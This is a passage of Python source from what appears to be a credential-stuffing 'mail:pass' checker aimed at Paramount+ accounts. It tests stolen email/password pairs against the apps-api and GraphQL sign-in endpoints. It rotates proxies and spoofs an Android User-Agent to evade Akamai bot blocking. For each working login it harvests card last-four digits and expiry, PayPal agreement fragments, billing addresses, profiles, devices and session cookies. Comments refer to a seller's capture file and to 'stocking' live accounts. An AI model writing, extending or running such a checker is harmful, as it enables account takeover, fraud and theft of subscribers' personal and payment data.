                                       "nextBillingDate",
                                       "renewalDate"))
                       or _deep(svod, ("expiry", "endDate")))
    cancel_date = _fmt_date(sub_status.get("cancel_date"))
    if sub_status.get("scheduled_for_cancellation"):
        status = "Active — scheduled to cancel"
    elif is_sub:
        status = "Active"
    elif user.get("isExSubscriber"):
        status = "Expired / former"
    elif is_sub is False and (user.get("isLoggedIn")
                              or user.get("isRegistered")):
        status = "No subscription"
    else:
        status = None
    payment = None
    if billing.get("isTypePaypal") or \
            billing.get("paypalBillingAgreementId"):
        payment = "PayPal"
    elif billing.get("isTypeCard") or billing.get("lastFour"):
        payment = "Card"
    elif billing.get("isTypeGift") and (is_sub or billing.get("lastFour")):
        payment = "Gift / partner"
    elif user.get("isPartnerSubscription"):
        payment = "Partner billed"
    first = _scalar(profile.get("first_name")) or \
        _scalar(billing.get("first_name"))
    last = _scalar(profile.get("last_name")) or \
        _scalar(billing.get("last_name"))
    name = _scalar(user.get("displayName")) or \
        (" ".join(x for x in (first, last) if x) or None)
    acct_email = _scalar(profile.get("email")) or \
        _scalar(billing.get("email")) or email
    addons = ent.get("addOns") or []
    cap = {
        "membership": plan,
        "plan": plan,
        "plan_id": package or _scalar(ent.get("packageId")),
        "plan_period": period,
        "subscription_status": status,
        "is_premium": is_sub, "is_expired": bool(user.get("isExSubscriber")) and is_sub is not True, "plan_type": None, "trial": None,
        "plan_active": is_sub,
        "ad_free": ad_free if isinstance(ad_free, bool) else None,
        "expiry": expiry,
        "next_payment_date": _fmt_date(
            _deep(current, ("nextBillingDate", "renewalDate",
                            "nextPaymentDate"))),
        "days_left": _days_left(expiry),
        "auto_renew": (False if sub_status.get(
            "scheduled_for_cancellation") else
            (True if is_sub else None)),
        "cancelled": bool(sub_status.get(
            "scheduled_for_cancellation")) if sub_status else None,
        "cancellation_date": cancel_date,
        "price": _scalar(_deep(current, ("price", "amount",
                                         "planPrice"))),
        "currency": _scalar(_deep(current, ("currency",))),
        "entitlements": (", ".join(str(a) for a in addons)
                         if addons else None),
        "package_source": _scalar(ent.get("packageSource")) or
        _scalar(svod.get("package_source")),
        "vendor": _scalar(ent.get("vendorCode")),
        "payment_method": payment,
        "payment_brand": _scalar(billing.get("cardType")),
        "payment_last4": _scalar(billing.get("lastFour")),
        "payment_expiry": (
            "%s/%s" % (billing.get("cardExpMonth"),
                       billing.get("cardExpYear"))
            if billing.get("cardExpMonth") else None),
        "billed_via": ("PayPal" if payment == "PayPal" else
                       "Partner" if user.get(
                           "isPartnerSubscription") else
                       "Paramount+ direct" if payment else None),
        "name": name,
        "first_name": first,
        "last_name": last,
        "email": acct_email,
        "email_masked": _mask_email(acct_email),
        "country": _country_label(
            user.get("userRegistrationCountry")
            or svod.get("userRegistrationCountry")
            or _deep(result, ("userRegistrationCountry",
                              "registrationCountry",
                              "countryCode", "country_code"))
            or billing.get("country")),
        "account_status": (
            "Suspended" if user.get("isSuspended") else
            "Active" if user.get("isLoggedIn") else None),
        "suspended": bool(user.get("isSuspended"))
        if "isSuspended" in user else None,
        "partner_subscription": bool(user.get(
            "isPartnerSubscription"))
        if "isPartnerSubscription" in user else None,
        "mvpd": bool(user.get("isMVPD")) if "isMVPD" in user
        else None,
        "comp_user": bool(user.get("isCompUser"))
        if "isCompUser" in user else None,
        "account_id": _scalar(user.get("regID")),
        "status_code": _scalar(user.get("statusCode")),
        "user_type": _scalar((user.get("tags") or {}).get("userType")),
        "user_status": _scalar((user.get("tags") or {}).get("userStatus")),
        "bundle_status": _scalar(svod.get("bundle_status")) or _scalar((user.get("tags") or {}).get("bundleStatus")),
        "svod_status": _scalar(svod.get("status")),
        "package_status": _scalar(svod.get("package_status")) or _scalar((user.get("tags") or {}).get("packageStatus")),
        "vendor_user_type": _scalar(svod.get("vendorUserType")),
        "packages": (", ".join(str(x) for x in svod.get("packages") or []) or None),
        "profile_type": _scalar(profile.get("profile_type")),
        "opt_in": profile.get("optIn") if isinstance(profile.get("optIn"), bool) else _scalar(profile.get("optIn")),
        "connections": (len(profile.get("connections")) if isinstance(profile.get("connections"), list) else None),
        "is_registered": bool(user.get("isRegistered")) if "isRegistered" in user else None,
        "is_active": bool(user.get("isActive")) if "isActive" in user else None,
        "is_ghost": bool(user.get("isGhost")) if "isGhost" in user else None,
        "third_party": bool(user.get("isThirdParty")) if "isThirdParty" in user else None,
        "recurly": bool(user.get("isRecurly")) if "isRecurly" in user else None,
        "reseller": bool(user.get("isReseller")) if "isReseller" in user else None,
        "unsupported_vendor": bool(user.get("isUnsupportedVendor")) if "isUnsupportedVendor" in user else None,
        "region_sunset": user.get("isUserRegionOnSunset") if isinstance(user.get("isUserRegionOnSunset"), bool) else None,
        "edu_profile": _scalar((user.get("edu") or {}).get("profile")),
        "scheduled_downgrade": bool(sub_status.get("scheduled_for_downgrade")) if sub_status else None,
        "scheduled_price_change": bool(sub_status.get("scheduled_for_price_change")) if sub_status else None,
        "user_can_cancel": bool(sub_status.get("user_can_cancel")) if sub_status else None,
        "billing_city": _scalar(billing.get("city")),
        "billing_state": _scalar(billing.get("state")),
        "billing_balance": _scalar(billing.get("balance")) if billing.get("balance") not in (None,"") else _scalar(billing.get("recurlyAccountBalance")),
        "card_expired": bool(billing.get("isExpired")) if "isExpired" in billing and payment == "Card" else None,
        "billing_id": _scalar(billing.get("id")),
        "multi_package_tracking": _scalar(ent.get("multiPackageTracking")) or _scalar(svod.get("multi_package_tracking")) or _scalar((user.get("tags") or {}).get("multiPackageTracking")),
        "package_status_raw": _scalar(svod.get("package_status_raw")),
        "package_list": (", ".join(str(x) for x in svod.get("package_list") or []) or None) if isinstance(svod.get("package_list"), list) else _scalar(svod.get("package_list")),
        "svod_issues": (", ".join(str(x) for x in svod.get("issues") or []) or None) if isinstance(svod.get("issues"), list) else _scalar(svod.get("issues")),
        "recurly_package": _scalar(svod.get("recurly_package")),
        "mvpd_authz": bool(user.get("isMVPDAuthZ")) if "isMVPDAuthZ" in user else None,
        "mvpd_authz_exsub": bool(user.get("isMVPDAuthZExSub")) if "isMVPDAuthZExSub" in user else None,
        "optimum": bool(user.get("isOptimum")) if "isOptimum" in user else None,
        "is_lc": bool(user.get("isLC")) if "isLC" in user else None,
        "is_cf": bool(user.get("isCF")) if "isCF" in user else None,
        "can_edit": bool(user.get("canEdit")) if "canEdit" in user else None,
        "native_device_link": bool(user.get("provideNativeDeviceSubSettingsLink")) if "provideNativeDeviceSubSettingsLink" in user else None,
        "edu_coupon": _scalar((user.get("edu") or {}).get("coupon")),
        "tags_package_source": _scalar((user.get("tags") or {}).get("packageSource")),
        "tags_vendor_code": _scalar((user.get("tags") or {}).get("vendorCode")),
        "mvpd_dispute": _scalar(user.get("mvpdDispute")),
        "downgrade_maintenance": bool(sub_status.get("downgrade_maintenance_mode")) if sub_status else None,
        "billing_address_1": _scalar(billing.get("address_1")),
        "billing_address_2": _scalar(billing.get("address_2")),
        "billing_zip": _scalar(billing.get("zip")),
        "billing_country": _scalar(billing.get("country")),
        "currency_subunits": _scalar(billing.get("currency_subunits")),
        "paypal_agreement": ("…%s" % str(billing.get("paypalBillingAgreementId"))[-4:]) if billing.get("paypalBillingAgreementId") else None,
        "recurly_instance": _scalar(billing.get("recurlyInstance")),
        "ftc_strategy": _scalar((billing.get("ftcGuidelines") or {}).get("strategy")),
        "subscription_start": _fmt_date(_deep(current, ("startDate", "createdAt", "subscriptionStart", "currentPeriodStart"))),
        "trial_end": _fmt_date(_deep(current, ("trialEnd", "trial_end", "trialEndDate"))),
        "profiles_count": None, "profiles": None,
        "devices_count": None, "devices": None,
        "capture_source": None, "tail_extra": None,
        "login_route": None,
        "ip_country": None,
        "session_cookies": None,
        "region": None,
        "live_check": live_check or None,
        "checked_at": datetime.now(timezone.utc).strftime(
            "%Y-%m-%d %H:%M UTC"),
    }
    return cap


def _merge_billing(result, billing):
    """Merge fetch-billing-data billingInfo (last4 source)."""
    if not isinstance(billing, dict) or not billing:
        return result
    result = dict(result or {})
    merged = dict(result.get("billingInfo") or {})
    for k, v in billing.items():
        if v not in (None, "", [], {}) and \
                merged.get(k) in (None, "", [], {}):
            merged[k] = v
    result["billingInfo"] = merged
    return result


def _next_data_capture(s):
    """Account page __NEXT_DATA__ deep extras (profiles/devices).

    Best-effort, cookie/web sessions only. Returns dict of
    capture fields found; never invents values.
    """
    out = {}
    try:
        resp = _request(s, "get", BASE + "/account/",
                        retries=0, timeout=CAPTURE_TIMEOUT)
        m = re.search(
            r'<script id="__NEXT_DATA__"[^>]*>(.*?)</script>',
            resp.text or "", re.S)
        if not m:
            return out
        data = json.loads(m.group(1))
    except Exception:
        return out
    profiles = _deep(data, ("profiles", "userProfiles"))
    if isinstance(profiles, list) and profiles:
        names = []
        for pr in profiles:
            if isinstance(pr, dict):
                n = _scalar(pr.get("name") or
                            pr.get("displayName") or
                            pr.get("profileName"))
                if n:
                    names.append(str(n))
        out["profiles_count"] = len(profiles)
        if names:
            out["profiles"] = ", ".join(names)
    devices = _deep(data, ("devices", "userDevices",
                           "registeredDevices"))
    if isinstance(devices, list) and devices:
        names = []
        for dv in devices:
            if isinstance(dv, dict):
                n = _scalar(dv.get("name") or dv.get("deviceName")
                            or dv.get("deviceType") or
                            dv.get("platform"))
                if n:
                    names.append(str(n))
        out["devices_count"] = len(devices)
        if names:
            out["devices"] = ", ".join(names)
    for cap_key, keys in (
            ("payment_last4", ("lastFour", "last4")),
            ("payment_brand", ("cardType", "cardBrand")),
            ("price", ("price", "planPrice")),
            ("currency", ("currency",)),
            ("next_payment_date", ("nextBillingDate",
                                   "nextPaymentDate"))):
        v = _deep(data, keys)
        if v not in (None, ""):
            out[cap_key] = (_fmt_date(v) if "date" in cap_key
                            else _scalar(v))
    return out


def _fetch_capture(s, email, host=None):
    """(capture, verdict, detail) via subscription+billing xhr.

    fetch-billing-data is the payment last4/brand/expiry/
    PayPal source (anonymous shape proven 2026-12-13 on www
    and intl hosts); it was previously never called. Cookie/
    web sessions get full capture; apps-api INTL sessions are
    not recognised by either xhr (labelled, never invented).
    """
    try:
        resp = _request(s, "get", (host or BASE) +
                        "/account/xhr/fetch-subscription-data/",
                        retries=0, timeout=CAPTURE_TIMEOUT)
    except Exception as exc:
        verdict = "network_timeout" if _is_timeout(exc) else "network"
        return None, verdict, "Paramount+ capture %s" % type(exc).__name__
    body = _json(resp)
    result = body.get("result") or {}
    user = result.get("user") or {}
    if resp.status_code in (403, 429) or not body:
        verdict, detail = classify_error(
            resp.status_code, resp.text or "")
        return None, verdict, detail
    alive = bool(user.get("isLoggedIn") or user.get("isRegistered")
                 or user.get("regID")
                 or (user.get("profile") or {}).get("email"))
    if not alive:
        return None, "session_expired", (
            "Paramount+ session is not signed in "
            "(isLoggedIn=false) — cookie/session dead or expired")
    sources = ["fetch-subscription-data"]
    # Billing: www first, intl fallback if billing empty.
    for url in ((host or BASE) +
                "/account/xhr/fetch-billing-data/",
                BILLING_DATA_URL,
                "https://www.intl.paramountplus.com"
                "/account/xhr/fetch-billing-data/"):
        bill = (result.get("billingInfo") or {})
        if bill.get("lastFour") or bill.get("cardType") or \
                bill.get("paypalBillingAgreementId"):
            break
        try:
            bresp = _request(s, "get", url, retries=0,
                             timeout=CAPTURE_TIMEOUT)
            bresult = (_json(bresp).get("result") or {})
            billing = bresult.get("billingInfo") or {}
            if billing:
                result = _merge_billing(result, billing)
                sources.append("fetch-billing-data")
        except Exception:
            pass
    keys = sorted(user.keys())
    live = "%s ok; user keys: %s" % (
        "+".join(sources), ", ".join(keys[:24]))
    cap = build_capture(email, result, live)
    cap["capture_source"] = "+".join(sources)
    if cap.get("payment_last4"):
        cap["capture_source"] += " (last4: billingInfo)"
    # Account-page extras fill only empty fields.
    for k, v in _next_data_capture(s).items():
        if v not in (None, "") and cap.get(k) in (None, ""):
            cap[k] = v
            if "account-page" not in cap["capture_source"]:
                cap["capture_source"] += "+account-page"
    return cap, None, ""


def _apps_capture(email, route, user_id, ip_country=None,
                  cookie_names=None):
    cap = build_capture(email, {"user": {}}, "")
    cap.update({
        "membership": "Paramount+ %s account" % route["region"],
        "plan": "Paramount+ %s account" % route["region"],
        "subscription_status": "Signed in — plan unknown "
                               "(apps-api exposes no "
                               "subscription; not proven free)",
        "is_premium": None, "plan_active": None,
        "plan_unknown": True,
        "account_id": _scalar(user_id),
        # Country: apps-api returns no account country (probed
        # live: login body is {success,userId} only, no profile/
        # subscription endpoint exists). Show the real signal —
        # the region route that accepted the account — labelled
        # as region, never an invented country.
        # US route only accepts US-registered accounts (INTL
        # accounts are invalid there, proven live), so a US
        # login IS the country proof. INTL login proves no
        # specific country -- labelled region, never invented.
        "country": ("United States \U0001f1fa\U0001f1f8"
                    if route["region"] == "US" else
                    "%s region (account country not exposed)"
                    % route["region"]),
        "region": route["region"],
        "login_route": "apps-api %s (%s)" % (route["region"],
                                             route["host"]),
        "ip_country": _scalar(ip_country),
        "session_cookies": (", ".join(sorted(cookie_names))
                            if cookie_names else None),
        "account_status": "Active",
        "is_registered": True, "is_active": True,
        "live_check": "apps-api %s login ok; web capture does "
                      "not recognise apps-api session, plan/"
                      "premium not exposed" % route["region"],
    })
    return cap


_ANDROID_UA = ("Dalvik/2.1.0 (Linux; U; Android 14; "
               "Pixel 8 Build/AP1A.240405.002)")


def _check_apps_route(route, email, password, session=None,
                      tail=None):
    """One apps-api login attempt on one regional route.

    Akamai fix 2026-12-13 (dummy probes): User-Agent "!"
    triggers Akamai 403 from this egress on every TLS
    impersonation; a real Android Dalvik UA passes and
    returns the real verdict (INTL+US, chrome/android TLS).
    """
    s = session or _session()
    url = ("https://%s/apps-api/v2.0/androidphone/auth/"
           "login.json" % route["host"])
    try:
        resp = _request(
            s, "post", url,
            params={"at": apps_at_token(route["app_secret"])},
            data={"j_username": email, "j_password": password},
            headers={"User-Agent": _ANDROID_UA,
                     "Accept-Encoding": "gzip",
                     "Connection": "Keep-Alive",
                     "Content-Type":
                     "application/x-www-form-urlencoded"})
    except Exception as exc:
        _bench_proxy(getattr(s, "_paramount_proxy", None), 600)
        verdict = "network_timeout" if _is_timeout(exc) else "network"
        return {"alive": False, "verdict": verdict,
                "detail": "Paramount+ %s apps-api %s — password "
                          "NOT tested" % (route["region"],
                                          type(exc).__name__),
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    body = _json(resp)
    if resp.status_code in (403, 406, 429) or not body:
        verdict, detail = classify_error(
            resp.status_code, resp.text or "")
        if resp.status_code in (403, 406):
            verdict = "bot_blocked"
            _bench_proxy(getattr(s, "_paramount_proxy", None), 600)
        return {"alive": False, "verdict": verdict,
                "detail": "%s (%s route)" % (detail,
                                             route["region"]),
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    _mark_good(getattr(s, "_paramount_proxy", None))
    if not body.get("success"):
        verdict, detail = classify_error(
            resp.status_code,
            "%s %s" % (body.get("errorCode") or "",
                        body.get("message") or ""))
        return {"alive": False, "verdict": verdict,
                "detail": "%s (%s route)" % (detail,
                                             route["region"]),
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    # Alive. Best-effort full web capture (works only if the
    # session cookies are web-recognised); else honest-minimal.
    ip_country = None
    try:
        ip_country = resp.headers.get(
            "x-request-ip-origin-country")
    except Exception:
        pass
    # Web capture never recognises INTL apps-api sessions
    # (proven live) — skip that doomed call on INTL, quick
    # single try on US only.
    if route["region"] == "US":
        cap, _verdict, _detail = _fetch_capture(s, email)
    else:
        cap = None
    if cap is None:
        cap = _apps_capture(email, route, body.get("userId"),
                            ip_country=ip_country,
                            cookie_names=list(
                                _session_cookies(s).keys()))
    else:
        cap["region"] = route["region"]
        cap["login_route"] = "apps-api %s (%s)" % (
            route["region"], route["host"])
        cap["ip_country"] = _scalar(ip_country)
        if not cap.get("country"):
            cap["country"] = ("%s region (account country "
                              "not exposed)" % route["region"])
        cap["live_check"] = (
            "apps-api %s login ok; " % route["region"]
            + (cap.get("live_check") or ""))
    if tail:
        cap = _merge_tail_capture(cap, tail)
    cookies = _session_cookies(s)
    return {"alive": True, "verdict": "alive", "detail": "",
            "capture": cap,
            "token": json.dumps(cookies) if cookies else ""}


def _merge_tail_capture(cap, tail):
    """Fill plan/premium/expiry from file capture tail.

    Apps-api exposes none of it; the tail is the seller's
    prior capture (CountrySort), labelled in live_check,
    never presented as freshly fetched. Premium = paid
    plan type + ACTIVE/ACTIVE_CANCELLED + expiry not past.
    """
    cap = dict(cap or {})
    plan = tail.get("plan")
    if not plan and (tail.get("plan_type")
                     or tail.get("package_source")):
        # premium_12 tail has Tier/Billing/Country, no Plan:
        # synthesise the plan label from those tail fields.
        bits = ["Paramount+",
                tail.get("plan_type") or "subscription"]
        if tail.get("billing_period"):
            bits.append(tail["billing_period"].lower())
        plan = " ".join(bits)
        if tail.get("country"):
            plan += " - " + tail["country"]
    if plan:
        cap["membership"] = plan
        cap["plan"] = plan
        cap["trial"] = "trial" in plan.lower() and \
            "no trial" not in plan.lower()
    if tail.get("trial") is not None:
        cap["trial"] = str(tail["trial"]).strip().lower() in (
            "yes", "true", "1", "trial")
    if tail.get("plan_type"):
        cap["plan_id"] = tail["plan_type"]
        cap["plan_type"] = tail["plan_type"]
    if tail.get("billing_period") and \
            tail["billing_period"].lower() != "none":
        cap["plan_period"] = tail["billing_period"].title()
    if tail.get("package_source"):
        src = tail["package_source"]
        cap["package_source"] = src
        cap["vendor"] = src
        billed = {"recurly": "Paramount+ direct (Recurly)",
                  "googleplay": "Google Play",
                  "appleitunes": "Apple iTunes",
                  "roku": "Roku", "amazonappstore": "Amazon",
                  "mvpd": "TV provider (MVPD)"}.get(
                      src.lower(), src)
        cap["billed_via"] = billed
        cap["payment_method"] = billed
        cap["mvpd"] = src.lower() == "mvpd"
        cap["partner_subscription"] = src.lower() in (
            "mvpd", "roku", "amazonappstore")
    for src_key, cap_key in (
            ("price", "price"), ("currency", "currency"),
            ("payment_brand", "payment_brand"),
            ("payment_last4", "payment_last4"),
            ("payment_expiry", "payment_expiry"),
            ("profiles", "profiles"), ("devices", "devices"),
            ("member_since", "subscription_start")):
        if tail.get(src_key) and cap.get(cap_key) in (None, ""):
            cap[cap_key] = tail[src_key]
    if tail.get("next_payment"):
        cap["next_payment_date"] = _fmt_date(tail["next_payment"])
    if tail.get("payment") and not cap.get("payment_method"):
        cap["payment_method"] = tail["payment"]
    if tail.get("paypal"):
        cap["payment_method"] = "PayPal"
        cap["billed_via"] = "PayPal"
    if tail.get("_extra"):
        cap["tail_extra"] = "; ".join(
            "%s=%s" % kv for kv in tail["_extra"].items())
    if tail.get("name"):
        cap["name"] = tail["name"]
        parts = tail["name"].split()
        if parts and not cap.get("first_name"):
            cap["first_name"] = parts[0]
        if len(parts) > 1 and not cap.get("last_name"):
            cap["last_name"] = " ".join(parts[1:])
    if tail.get("country"):
        cap["country"] = _COUNTRY_NAMES.get(
            tail["country"].strip().upper(), tail["country"])
    raw_expiry = str(tail.get("expiry") or "").strip()
    expiry = None if raw_expiry.upper() in (
        "", "N/A", "NA", "NONE", "UNKNOWN", "-") \
        else _fmt_date(raw_expiry)
    if expiry or not cap.get("expiry"):
        cap["expiry"] = expiry
    if expiry:
        cap["days_left"] = _days_left(expiry)
    status = (tail.get("package_status") or "").upper()
    if status:
        cap["package_status"] = status
        cap["subscription_status"] = status.replace("_", " ").title()
        cap["cancelled"] = "CANCELLED" in status
        cap["auto_renew"] = status == "ACTIVE"
    plan_l = (plan or "").lower()
    type_l = (tail.get("plan_type") or "").lower()
    paid = type_l in ("standard", "premium", "ads",
                      "mobile-only", "basic", "essential",
                      "showtime") or any(
        k in plan_l for k in ("premium", "standard", "ads",
                              "mobile", "basic", "essential",
                              "showtime", "mvpd"))
    if not paid and not type_l and tail.get("package_source"):
        # premium_12 rows without Tier but with a paid billing
        # source + subscription status are paid accounts
        # (ACTIVE_CANCELLED = premium till expiry, ON_HOLD =
        # expired), never Free.
        paid = (tail.get("package_status") or "").upper() \
            .startswith(("ACTIVE", "ON_HOLD"))
    not_expired = cap.get("days_left") is None or \
        cap["days_left"] >= 0
    active = status.startswith("ACTIVE") or (
        not status and not_expired and bool(expiry))
    if paid and active and not_expired:
        cap["is_premium"] = True
    elif paid or "free" in plan_l or status in (
            "FREE", "NONE", "NO_SUBSCRIPTION", "INACTIVE",
            "CANCELLED", "EXPIRED", "ON_HOLD"):
        cap["is_premium"] = False
    elif cap.get("is_premium") is not True:
        # Tail proves neither paid nor free: stay unknown,
        # never lump alive accounts in with Free.
        cap["is_premium"] = None
    cap["plan_active"] = (True if cap["is_premium"] is True
                          else False if paid else None)
    # Alive login but subscription ended / on hold = Expired,
    # never lumped in with Free (other checkers count these
    # as invalid; we show them separately).
    cap["is_expired"] = bool(paid and (
        not not_expired or status == "ON_HOLD"))
    if cap["is_expired"] and not cap["is_premium"]:
        cap["subscription_status"] = (
            "On hold" if status == "ON_HOLD"
            else "Expired (login alive)")
    if cap["is_premium"] and cap.get("auto_renew"):
        cap["next_payment_date"] = expiry
    cap["ad_free"] = type_l == "premium" or \
        "premium" in plan_l or "showtime" in plan_l
    cap["capture_source"] = (
        (cap.get("capture_source") or "apps-api login")
        + "+file-tail")
    if not cap.get("payment_last4"):
        cap["live_check"] = ((cap.get("live_check") or "")
                             + "; last4 not in tail/apps-api — "
                               "cookie session needed")
    cap["live_check"] = ((cap.get("live_check") or "")
                         + "; plan/expiry from file capture tail")
    return cap

_SIGNIN_QUERY = (
    "mutation SignIn($formFields: SignInFormFields!) { "
    "signIn(formFields:$formFields) { userId success message "
    "maxLoginAttempts } }")
_USERCTX_QUERY = (
    "query UserContext { userFullProfile { "
    "activeProfile { profileType locale } "
    "entitlement { multiPackageTracking } "
    "cbsPackageInfo { packageSource packageStatus "
    "billingCadence planType productName packageCode "
    "vendorCode } accountProfiles { profileType } "
    "userStatus { description } userRegistrationCountry "
    "isLoggedIn optIn } }")


def _gql_post(s, host, path, query, variables, source):
    return _request(
        s, "post", host + path,
        json={"query": query, "variables": variables},
        headers={"Content-Type": "application/json",
                 "apollo-require-preflight": "true",
                 "request-source": source,
                 "Origin": host,
                 "Referer": host + "/account/signin/"})


def _check_graphql_route(route, email, password, tail=None):
    """GraphQL signIn (Terra Nova) — live-proven 2026-12-15.

    POST /api/tn/signup/graphql/ signIn, no captcha/tk_trp,
    sets real web session; fetch-subscription-data +
    userContext then expose package (NEW_FREE_PACKAGE=Free
    proven; CF/LC/LCP codes/isSubscriber=premium).
    """
    host = "https://" + route["host"]
    s = _session()
    try:
        _request(s, "get", host + "/account/signin/",
                 retries=0, timeout=(2, 5))
    except Exception:
        pass
    try:
        resp = _gql_post(s, host, "/api/tn/signup/graphql/",
                         _SIGNIN_QUERY,
                         {"formFields": {"email": email,
                                         "password": password}},
                         "signIn")
    except Exception as exc:
        verdict = "network_timeout" if _is_timeout(exc) else "network"
        return {"alive": False, "verdict": verdict,
                "detail": "Paramount+ %s GraphQL %s — password "
                          "NOT tested" % (route["region"],
                                          type(exc).__name__),
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    body = _json(resp)
    signin = ((body.get("data") or {}).get("signIn") or {})
    if resp.status_code in (403, 429) or not body or \
            (body.get("errors") and not signin):
        text = resp.text or ""
        verdict, detail = classify_error(resp.status_code, text)
        if resp.status_code == 403:
            verdict = "bot_blocked"
        return {"alive": False, "verdict": verdict,
                "detail": "%s (%s GraphQL route)" % (
                    detail, route["region"]),
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    if not signin.get("success"):
        msg = str(signin.get("message") or "").lower()
        if "invalid_credential" in msg or "invalid" in msg:
            verdict, detail = "wrong_password", (
                "Paramount+ GraphQL rejected the "
                "email/password (%s route, real verdict)"
                % route["region"])
        elif "captcha" in msg or "recaptcha" in msg:
            verdict, detail = "captcha", (
                "Paramount+ GraphQL asked captcha (%s)"
                % route["region"])
        elif "lock" in msg or "attempt" in msg:
            verdict, detail = "rate_limited", (
                "Paramount+ login attempts limited (%s)"
                % route["region"])
        else:
            verdict, detail = "login_rejected", (
                "Paramount+ GraphQL signIn failed: %s (%s)"
                % (signin.get("message"), route["region"]))
        return {"alive": False, "verdict": verdict,
                "detail": detail,
                "capture": {"email": email,
                            "email_masked": _mask_email(email)},
                "token": ""}
    cap, _v, _d = _fetch_capture(s, email, host=host)
    if cap is None:
        cap = _apps_capture(email, route, signin.get("userId"))
    # userContext cbsPackageInfo merge (plan proof)
    try:
        uresp = _gql_post(s, host, "/api/tn/app-shell/graphql/",
                          _USERCTX_QUERY, {}, "userContext")
        prof = (( _json(uresp).get("data") or {})
                .get("userFullProfile") or {})
    except Exception:
        prof = {}
    pkgs = prof.get("cbsPackageInfo") or []
    if pkgs and isinstance(pkgs[0], dict):
        p = pkgs[0]
        code = str(p.get("packageCode") or "")
        cap["plan_id"] = code or cap.get("plan_id")
        cap["package_source"] = _scalar(
            p.get("packageSource")) or cap.get("package_source")
        cap["package_status"] = _scalar(
            p.get("packageStatus")) or cap.get("package_status")
        if p.get("billingCadence"):
            cap["plan_period"] = str(p["billingCadence"]).title()
        if p.get("planType"):
            cap["plan_type"] = p["planType"]
        if code.upper() in ("NEW_FREE_PACKAGE", "FREE",
                            "FREE_PACKAGE"):
            cap["is_premium"] = False
            cap["plan_active"] = False
            cap["plan"] = "Free / no subscription"
            cap["membership"] = cap["plan"]
            cap["subscription_status"] = "No subscription"
        elif code:
            cap["is_premium"] = True
            cap["plan_active"] = True
            cap["plan"] = _scalar(p.get("productName")) or \
                cap.get("plan") or "Paramount+ Premium"
            cap["membership"] = cap["plan"]
            cap["subscription_status"] = (
                "On hold" if "HOLD" in str(
                    p.get("packageStatus") or "").upper()
                else "Active")
            cap["is_expired"] = "HOLD" in str(
                p.get("packageStatus") or "").upper()
    _country = _country_label(
        prof.get("userRegistrationCountry")) or \
        _country_from_locale(
            (prof.get("activeProfile") or {}).get("locale")) or \
        _country_from_locale(prof.get("locale"))
    if _country:
        cap["country"] = _country
    elif route["region"] == "US" and (
            not cap.get("country")
            or "not exposed" in str(cap.get("country"))):
        cap["country"] = "United States \U0001f1fa\U0001f1f8"
    profiles = prof.get("accountProfiles") or []
    if profiles:
        cap["profiles_count"] = len(profiles)
    cap["region"] = route["region"]
    cap["login_route"] = "GraphQL signIn %s (%s)" % (
        route["region"], route["host"])
    cap["capture_source"] = (
        (cap.get("capture_source") or "") +
        "+graphql-userContext").strip("+")
    cap["live_check"] = (
        "GraphQL signIn %s ok; package proven via "
        "userContext/fetch-subscription-data"
        % route["region"])
    if tail:
        # Live plan wins; tail only fills gaps.
        live_premium = cap.get("is_premium")
        cap = _merge_tail_capture(cap, tail)
        if live_premium is not None:
            cap["is_premium"] = live_premium
    cookies = _session_cookies(s)
    return {"alive": True, "verdict": "alive", "detail": "",
            "capture": cap,
            "token": json.dumps(cookies) if cookies else ""}



def _apps_with_retry(route, email, password, tail=None):
    """Apps-api login, retrying infra verdicts on fresh
    egresses (tarpitted one is benched in _check_apps_route).
    A lone egress timeout must not leave the account in the
    retrying file (Paramount recheck 2026-12-16: 6-8 of 18
    retrying on timeouts while other egresses answered)."""
    result = _check_apps_route(route, email, password, tail=tail)
    # Try every egress in the pool before retrying verdict:
    # blocked forwarders bench 600s, so rotation walks to
    # the answering egress within one account check.
    for _try in range(len(_proxies())):
        if result["alive"] or result["verdict"] not in (
                "network", "network_timeout", "bot_blocked"):
            break
        result = _check_apps_route(route, email, password,
                                   tail=tail)
    return result


def _plan_unknown_verdict(result):
    """Alive but plan unproven (apps-api, no tail): verdict
    plan_unknown so intake requeues / recheck keeps instead
    of stocking or killing it. Premium/free keep 'alive'."""
    cap = result.get("capture") or {}
    if result.get("alive") and cap.get("is_premium") is None:
        result = dict(result)
        result["verdict"] = "plan_unknown"
        cap = dict(cap)
        cap["plan_unknown"] = True
        result["capture"] = cap
    return result


def check_paramount_account(email, password, session=None,
                            tail=None):
    """Mail:pass check: apps-api INTL -> US, web fallback.

    One attempt per route; a route's invalid verdict falls
    through to the next region (accounts are region-locked),
    stop verdicts (rate/captcha) stop immediately. Web login
    only if apps-api was unreachable/blocked on both routes —
    its invalid verdict is recaptcha-masked (login_rejected).
    """
    routes = APPS_ROUTES
    hint = (tail or {}).get("country") or ""
    if hint:
        # Country routing: BR/AR/MX/... -> INTL, US -> US.
        # Other region only as fallback on definitive
        # wrong_password (handled in loop below).
        want = _route_for_country(hint)
        routes = tuple(sorted(
            APPS_ROUTES,
            key=lambda r: r["region"] != want))
    last = None
    for idx, route in enumerate(routes):
        # Apps-api FIRST (2026-12-16 retrying 15/16): GraphQL
        # is Akamai-403 on every egress and burned (10,20)s
        # timeouts per account before the working route;
        # stock recheck timed out at 280s. Apps gives the
        # real alive/wrong verdict; GraphQL only enriches
        # plan/country for alive plan-unknown accounts.
        if session is not None:
            result = _check_apps_route(route, email, password,
                                       session=session, tail=tail)
        else:
            result = _apps_with_retry(route, email, password,
                                      tail=tail)
        if result["alive"]:
            cap = result.get("capture") or {}
            if session is None and cap.get("is_premium") is None \
                    and _gql_allowed():
                gql = _check_graphql_route(route, email,
                                           password, tail=tail)
                _gql_result(gql["verdict"])
                if gql["alive"] and (gql.get("capture") or {}).get(
                        "is_premium") is not None:
                    return _plan_unknown_verdict(gql)
            return _plan_unknown_verdict(result)
        last = result
        if result["verdict"] in ("rate_limited", "captcha"):
            return result
        # bot_blocked/network_timeout on one region host is
        # NOT a stop verdict: Akamai blocks per host/egress
        # and accounts are region-locked, so the other route
        # may answer alive (2026-12-16: US stock accounts
        # bot_blocked on INTL, never tried US -> retrying).
        if idx == 0 and hint and \
                result["verdict"] not in (
                    "wrong_password", "bot_blocked",
                    "network_timeout", "network"):
            return result
